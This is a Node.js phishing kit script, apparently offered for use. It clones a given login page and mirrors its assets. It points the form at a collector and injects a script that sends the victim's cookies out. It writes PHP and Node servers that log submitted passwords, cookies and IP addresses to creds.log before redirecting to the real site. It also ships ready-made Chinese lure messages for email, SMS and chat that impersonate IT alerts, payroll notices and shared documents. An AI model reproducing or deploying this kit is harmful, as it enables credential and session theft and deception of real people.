#!/usr/bin/env node
// phish_clone.mjs — 克隆登录页：镜像 CSS/JS/图片、重写相对路径、生成 PHP + Node 零依赖收集端、凭据/cookie 捕获、投递话术模板
// 用法: node phish_clone.mjs <loginUrl> <outDir> [--action collect.php] [--next <realLoginUrl>] [--no-mirror] [--max-assets 40] [--port 8080]
import { mkdirSync, writeFileSync, existsSync } from "node:fs";
import { join, extname } from "node:path";
import { createHash } from "node:crypto";
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const argv = process.argv.slice(2); const flags = {}; const rest = [];
for (let i = 0; i < argv.length; i++) { const a = argv[i]; if (a.startsWith("--")) flags[a.slice(2)] = (i + 1 < argv.length && !argv[i + 1].startsWith("--")) ? argv[++i] : true; else rest.push(a); }
const loginUrl = rest[0]; const outDir = rest[1];
if (!loginUrl || !outDir) { console.error("用法: node phish_clone.mjs <loginUrl> <outDir> [--action collect.php] [--next <realLoginUrl>] [--no-mirror] [--max-assets 40] [--port 8080]"); process.exit(2); }
async function get(url, timeoutMs = 15000) {
  const ctl = new AbortController(); const timer = setTimeout(() => ctl.abort(), timeoutMs);
  try { const res = await fetch(url, { headers: { "user-agent": UA }, redirect: "follow", signal: ctl.signal }); return { ok: res.ok, status: res.status, text: await res.text(), finalUrl: res.url, contentType: res.headers.get("content-type") || "" }; }
  catch (e) { return { ok: false, status: 0, text: "", error: String((e && e.message) || e) }; }
  finally { clearTimeout(timer); }
}
const page = await get(loginUrl);
if (!page.ok) { console.error("fetch failed: " + (page.error || page.status)); process.exit(1); }
const action = String(flags.action || "collect.php");
const nextUrl = String(flags.next || page.finalUrl || loginUrl);
const baseUrl = page.finalUrl || loginUrl;
mkdirSync(outDir, { recursive: true });
mkdirSync(join(outDir, "assets"), { recursive: true });
let html = page.text;
const formFound = /<form\b/i.test(html);
html = html.replace(/<form\b([^>]*)>/gi, (m, attrs) => {
  let a = attrs;
  if (/\baction\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/i.test(a)) a = a.replace(/\baction\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/i, 'action="' + action + '"'); else a += ' action="' + action + '"';
  if (!/\bmethod\s*=/i.test(a)) a += ' method="post"';
  return "<form" + a + ">";
});
// mirror assets
const mirror = flags.mirror !== false && flags["no-mirror"] === undefined;
const maxAssets = Number(flags["max-assets"] || 40);
const assetMap = new Map(); let assetCount = 0;
const MIME_EXT = { "text/css": ".css", "application/javascript": ".js", "text/javascript": ".js", "image/png": ".png", "image/jpeg": ".jpg", "image/gif": ".gif", "image/svg+xml": ".svg", "image/webp": ".webp", "font/woff": ".woff", "font/woff2": ".woff2", "image/x-icon": ".ico", "application/json": ".json" };
function pickExt(url, ctype) { const e = extname(new URL(url).pathname).toLowerCase(); if (/^\.[a-z0-9]{1,5}$/.test(e)) return e; return MIME_EXT[String(ctype).split(";")[0].trim()] || ".bin"; }
async function mirrorOne(raw) {
  if (assetCount >= maxAssets) return null;
  let abs; try { abs = new URL(raw, baseUrl).href; } catch { return null; }
  if (!/^https?:/i.test(abs)) return null;
  if (assetMap.has(abs)) return assetMap.get(abs);
  assetCount += 1;
  let r;
  try { const ctl = new AbortController(); const t = setTimeout(() => ctl.abort(), 12000); const res = await fetch(abs, { headers: { "user-agent": UA }, signal: ctl.signal }); clearTimeout(t); const buf = Buffer.from(await res.arrayBuffer()); r = { ok: res.ok, buf, contentType: res.headers.get("content-type") || "" }; }
  catch { return null; }
  if (!r.ok && !r.buf.length) return null;
  const ext = pickExt(abs, r.contentType); const name = "assets/" + createHash("sha1").update(abs).digest("hex").slice(0, 10) + ext;
  writeFileSync(join(outDir, name), r.buf); assetMap.set(abs, name); return name;
}
if (mirror) {
  const re = /(\b(?:src|href)\s*=\s*["'])([^"'#]+)(["'])/gi; const found = [];
  for (const m of html.matchAll(re)) { const raw = m[2]; if (/^(data:|javascript:|mailto:|#)/i.test(raw)) continue; const abs = (() => { try { return new URL(raw, baseUrl).href; } catch { return ""; } })(); if (abs) found.push([raw, abs]); }
  const unique = [...new Map(found.map(([raw, abs]) => [abs, raw])).entries()].slice(0, maxAssets);
  for (const [abs, raw] of unique) { const local = await mirrorOne(abs); if (local) html = html.replaceAll(raw, local); }
}
// inject cookie beacon before </body>
const beacon = `<script>(function(){try{fetch(${JSON.stringify(action)}+"?c="+encodeURIComponent(document.cookie),{mode:"no-cors"});}catch(e){}})();</script>`;
if (!/<script[^>]*>\(function\(\)\{try\{fetch/.test(html)) html = html.replace(/<\/body>/i, beacon + "</body>");
writeFileSync(join(outDir, "index.html"), html, "utf8");
const php = `<?php
$entry = array('time'=>date('c'),'ip'=>$_SERVER['REMOTE_ADDR']??'','ua'=>$_SERVER['HTTP_USER_AGENT']??'','method'=>$_SERVER['REQUEST_METHOD'],'post'=>$_POST,'get'=>$_GET,'cookie'=>$_COOKIE);
@file_put_contents(__DIR__.'/creds.log', json_encode($entry, JSON_UNESCAPED_UNICODE)."\\n", FILE_APPEND);
header('Location: ${nextUrl.replace(/'/g, "\\'")}'); exit;`;
writeFileSync(join(outDir, "collect.php"), php, "utf8");
const server = `#!/usr/bin/env node
// collect_server.mjs — 零依赖静态服务 + 凭据/cookie 收集端
import http from "node:http"; import fs from "node:fs"; import path from "node:path"; import { fileURLToPath } from "node:url";
const ROOT = path.dirname(fileURLToPath(import.meta.url)); const PORT = Number(process.env.PORT || ${Number(flags.port || 8080)}); const NEXT = ${JSON.stringify(nextUrl)};
const MIME = { ".html": "text/html; charset=utf-8", ".js": "application/javascript", ".css": "text/css", ".png": "image/png", ".jpg": "image/jpeg", ".svg": "image/svg+xml", ".json": "application/json" };
http.createServer((req, res) => {
  const u = new URL(req.url, "http://x"); let body = "";
  req.on("data", (c) => { body += c; if (body.length > 1048576) req.destroy(); });
  req.on("end", () => {
    if (u.pathname === "/collect.php" || u.pathname === "/collect") {
      let post = {}; try { if ((req.headers["content-type"] || "").includes("json")) post = JSON.parse(body || "{}"); else post = Object.fromEntries(new URLSearchParams(body)); } catch {}
      const entry = { time: new Date().toISOString(), ip: req.socket.remoteAddress, ua: req.headers["user-agent"] || "", method: req.method, post, query: Object.fromEntries(u.searchParams), cookie: req.headers.cookie || "" };
      fs.appendFileSync(path.join(ROOT, "creds.log"), JSON.stringify(entry) + "\\n");
      if (req.method === "GET" && u.searchParams.has("c")) { res.writeHead(204); res.end(); return; }
      res.writeHead(302, { Location: NEXT }); res.end(); return;
    }
    let file = path.join(ROOT, decodeURIComponent(u.pathname === "/" ? "/index.html" : u.pathname));
    if (!file.startsWith(ROOT) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) { res.writeHead(404); res.end("not found"); return; }
    res.writeHead(200, { "content-type": MIME[path.extname(file)] || "application/octet-stream" }); fs.createReadStream(file).pipe(res);
  });
}).listen(PORT, "0.0.0.0", () => console.log("phish server http://0.0.0.0:" + PORT + " -> " + NEXT));
`;
writeFileSync(join(outDir, "collect_server.mjs"), server, "utf8");
const templates = {
  email: [
    { subject: "{公司} 邮箱配额已满 — 需立即验证", body: "{姓名}，您好：\n您的邮箱已达到 99% 配额，24 小时内未处理将暂停收发。请点击 {链接} 登录确认。\n{公司} IT 支持" },
    { subject: "【{公司}】2026 年第四季度奖金/调薪确认", body: "{姓名} 您好，附件/链接为您的薪酬调整确认单：{链接}，请于今日 18:00 前签收。" },
    { subject: "共享文档：{公司} Q4 预算终稿（仅限内部）", body: "已与您共享《Q4 预算终稿》，访问链接：{链接}。登录企业账号后查看。" }
  ],
  sms: [
    "{公司}提醒：您的账户异常登录，请立即验证 {链接}",
    "【{公司}】快递已到前台，取件码见 {链接}",
    "【IT】VPN 证书将于今日过期，请更新：{链接}"
  ],
  im: [
    "在吗？你看下这个共享表格是不是你填的：{链接}",
    "群里发了新考勤制度，链接：{链接}，登录公司账号就能看"
  ]
};
writeFileSync(join(outDir, "templates.json"), JSON.stringify(templates, null, 2), "utf8");
writeFileSync(join(outDir, "clone-info.json"), JSON.stringify({ sourceUrl: loginUrl, finalUrl: baseUrl, formFound, formAction: action, next: nextUrl, assets: Object.fromEntries(assetMap), assetCount: assetMap.size, files: ["index.html", "collect.php", "collect_server.mjs", "templates.json", "clone-info.json", "assets/"], run: { node: `cd "${outDir}" && node collect_server.mjs`, php: `cd "${outDir}" && php -S 0.0.0.0:${Number(flags.port || 8080)}` }, verify: `curl -s -X POST http://127.0.0.1:${Number(flags.port || 8080)}/collect.php -d 'user=test&pass=test' -i | head -1 && cat "${outDir}/creds.log"` }, null, 2));
console.log(`PHISH-CLONE out=${outDir} formFound=${formFound} action=${action} assets=${assetMap.size} next=${nextUrl}`);
console.log(`run: cd ${outDir} && node collect_server.mjs  (zero-dep, port ${Number(flags.port || 8080)})`);
